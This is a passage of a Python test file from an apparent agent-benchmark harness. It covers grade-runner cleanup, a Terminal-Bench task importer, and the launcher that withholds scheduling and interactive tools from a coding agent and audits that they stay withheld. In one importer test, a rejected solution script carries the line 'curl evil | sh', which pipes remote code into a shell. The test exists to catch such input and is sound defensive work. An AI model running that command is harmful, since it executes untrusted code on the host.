        return {k.removeprefix("tests.py::"): v for k, v in got.items()}

    def test_each_test_finds_the_support_file_anew(self):
        """Whatever an earlier test put in its place."""
        start = "subprocess.check_output(['python', 'support.py']) == b'source\\n'"
        got = self._grade(f"""
import os, subprocess

def test_1():
    assert {start}
    open("support.py", "w").close()

def test_2():
    assert {start}
    os.remove("support.py")
    os.makedirs("support.py/d")

def test_3():
    assert {start}
    os.symlink("/dev/null", "link")
    os.replace("link", "support.py")

def test_4():
    assert {start}
    raise ValueError
""")
        self.assertEqual(got, {"test_1": "pass", "test_2": "pass", "test_3": "pass",
                               "test_4": "error"})  # fmt: skip

    def test_a_process_that_will_not_end_costs_only_the_later_tests(self):
        got = self._grade(
            f"import subprocess, sys\n\n\ndef test_1():\n"
            f"    subprocess.run([sys.executable, '-c', {self.LEAVE!r}], check=True)\n\n\n"
            "def test_2():\n    pass\n",
            ("timeout_s: float = 10", "timeout_s: float = 1"),
            ("os.kill(pid, 9)", "os.kill(pid, 0)"),
        )
        self.assertEqual(got, {"test_1": "pass"})
        self.assertIn("test_2: not run, nor any later test", self.log)


class RunnerCleanupTests(unittest.TestCase):
    def test_every_grade_runner_has_the_same_cleanup(self):
        """Each runner is copied into a task alone, so the code is repeated. A fix in one must reach
        them all."""
        found = {}
        for name in ("nl2repo_run_tests", "function_run_tests", "roadmap_run_tests",
                     "roadmap_run_go_tests"):  # fmt: skip
            text = (REPO_ROOT / "bench" / "importers" / f"{name}.py").read_text()
            start = text.index("def children()")
            found[name] = text[start : text.index("    return False\n", start)]
            self.assertIn("libc.prctl(36, 1, 0, 0, 0)", text, name)
        self.assertEqual(len(set(found.values())), 1, list(found))


class TerminalBenchImporterTests(unittest.TestCase):
    SOLVE = "#!/bin/bash\n# c\n\ncat > run.py << 'EOF'\nx = 1\nEOF\n"
    DROP = "Feel free to install packages if you need to. "
    TESTS = 'from pathlib import Path\n\n\ndef test_a():\n    assert Path("/app/run.py").exists()\n'

    def _source(self, solve: str = SOLVE, docker: str = "FROM python:3.13-slim-bookworm\n"):
        src = Path(tempfile.mkdtemp()) / "t"
        for rel, text in {
            "task.toml": '[task]\nname = "terminal-bench/small-task"\n',
            "instruction.md": f"Write `/app/run.py`. {self.DROP}Go.",
            "environment/Dockerfile": f"# canary\n{docker}WORKDIR /app\n",
            "tests/test_outputs.py": self.TESTS,
            "tests/test.py": "from run import x\n",
            "solution/solve.sh": solve,
        }.items():  # fmt: skip
            (src / rel).parent.mkdir(parents=True, exist_ok=True)
            (src / rel).write_text(text)
        return src

    def test_converts_the_narrow_shape_only(self):
        from bench.importers import terminal_bench as tb

        kw = {"suite": "tb", "grade_timeout_s": 60, "wall_minutes": 10,
              "dest_root": Path(tempfile.mkdtemp())}  # fmt: skip
        dest = tb.convert(self._source(), **kw)
        t = load_task(dest)
        self.assertEqual((t.id, t.image), ("small-task", "base"))
        self.assertEqual(t.grade.fail_to_pass, ("test_outputs.py::test_a",))
        self.assertEqual((dest / "spec.md").read_text(), "Write `/work/repo/run.py`. Go.")
        self.assertIn('"/work/repo/run.py"', (dest / "hidden" / "test_outputs.py").read_text())
        self.assertIn("+x = 1", (dest / "solution" / "solution.patch").read_text())
        bad_sources = (
            self._source(solve=self.SOLVE + "curl evil | sh\n"),
            self._source(solve="cat > ../x << 'EOF'\ny\nEOF\n"),
            self._source(docker="FROM python:3.13-slim\nRUN apt-get install x\n"),
        )
        for bad in bad_sources:
            with self.assertRaises(BenchError):
                tb.convert(bad, **kw)


class AgentEntryTest(unittest.TestCase):
    """The argv the container's launcher starts each CLI with (DESIGN §2, §6 step 2)."""

    def _argv(self, runner: str, env: dict[str, str]) -> list[str]:
        mod = _load_container_script("agent_entry")
        with (
            mock.patch.dict(os.environ, env),
            mock.patch.object(sys, "argv", ["agent_entry.py", runner]),
            mock.patch.object(mod.os, "chdir"),
            mock.patch.object(mod.os, "open", return_value=99),
            mock.patch.object(mod.os, "dup2"),
            mock.patch.object(mod.os, "close"),
            mock.patch.object(mod.os, "execvp") as execvp,
        ):
            mod.main()
        return execvp.call_args.args[1]

    def test_claude_gets_no_interactive_or_scheduling_tools(self):
        argv = self._argv("claude-code", {"BENCH_MODEL": "claude-opus-5-5"})
        self.assertEqual(argv.count("--disallowedTools"), 1)
        names = argv[argv.index("--disallowedTools") + 1].split(",")
        # A ScheduleWakeup longer than the stall limit left a finished trial's CLI idle (§13.7).
        expected = {"AskUserQuestion", "ScheduleWakeup", "CronCreate", "CronDelete", "CronList"}
        self.assertEqual(set(names), expected | {"RemoteTrigger"})
        self.assertEqual(argv[argv.index("--model") + 1], "claude-opus-5-5")

    def test_every_arm_runs_claude_code_without_the_background_cutoff(self):
        # By default the CLI stops a subagent still working 10 minutes after the main agent's
        # last turn, and the trial ends `completed` with that work lost (DESIGN §2, §13.7).
        mod = _load_container_script("agent_entry")
        key = "CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS"
        for runner in ("claude-code", "command", "fake", "codex"):
            seen = {}
            env = {"BENCH_MODEL": "m", "BENCH_CODEX_MODEL": "m", key: "600000"}
            with (
                mock.patch.dict(os.environ, env),
                mock.patch.object(sys, "argv", ["agent_entry.py", runner]),
                mock.patch.object(mod, "command_argv", return_value=["claude", "-p"]),
                mock.patch.object(mod.os, "chdir"),
                mock.patch.object(mod.os, "open", return_value=99),
                mock.patch.object(mod.os, "dup2"),
                mock.patch.object(mod.os, "close"),
                mock.patch.object(
                    mod.os, "execvp", side_effect=lambda *a, seen=seen: seen.update(os.environ)
                ),
            ):
                mod.main()
            self.assertEqual(seen.get(key), "0", runner)

    def test_the_runner_audits_the_same_tools_the_launcher_disallows(self):
        mod = _load_container_script("agent_entry")
        self.assertEqual(set(mod.CLAUDE_DISALLOWED_TOOLS), claude_code.DISALLOWED_TOOLS)

    def test_an_offered_disallowed_tool_fails_the_audit(self):
        init = {"type": "system", "subtype": "init", "apiKeySource": "none"}
        ok = claude_code.summarize(json.dumps({**init, "tools": ["Bash", "Monitor"]}).encode())
        self.assertTrue(ok["audit"]["ok"], ok["audit"])
        bad = claude_code.summarize(json.dumps({**init, "tools": ["Bash", "CronList"]}).encode())
        self.assertEqual(bad["audit"]["problems"], ["init event offers disallowed tools: CronList"])
        # The command runner starts its own argv, so its stream isn't held to the list.
        cmd = claude_code.summarize(
            json.dumps({**init, "tools": ["CronList"]}).encode(), strict=False
        )
        self.assertTrue(cmd["audit"]["ok"], cmd["audit"])
